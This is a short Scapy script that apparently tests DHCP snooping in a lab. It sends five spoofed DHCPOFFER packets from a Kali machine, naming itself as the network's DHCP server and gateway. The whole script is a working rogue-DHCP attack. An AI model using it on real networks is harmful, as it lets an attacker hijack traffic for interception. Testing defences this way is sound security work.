from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp
# 5 unsolicited DHCPOFFERs from Kali to PC1 (test of the 2nd layer of DHCP snooping)
PC1 = "00:50:79:66:68:00"; KALI = "00:50:56:00:10:66"
mac = bytes.fromhex(PC1.replace(":", ""))
pkt = (Ether(src=KALI, dst="ff:ff:ff:ff:ff:ff") / IP(src="10.0.10.66", dst="255.255.255.255") /
       UDP(sport=67, dport=68) / BOOTP(op=2, yiaddr="10.0.10.120", siaddr="10.0.10.66", chaddr=mac, xid=0x1234) /
       DHCP(options=[("message-type", "offer"), ("server_id", "10.0.10.66"), ("router", "10.0.10.66"),
                     ("subnet_mask", "255.255.255.0"), ("lease_time", 120), "end"]))
sendp(pkt, iface="eth0", count=5, inter=0.5, verbose=False)
print("5 DHCPOFFERs sent")
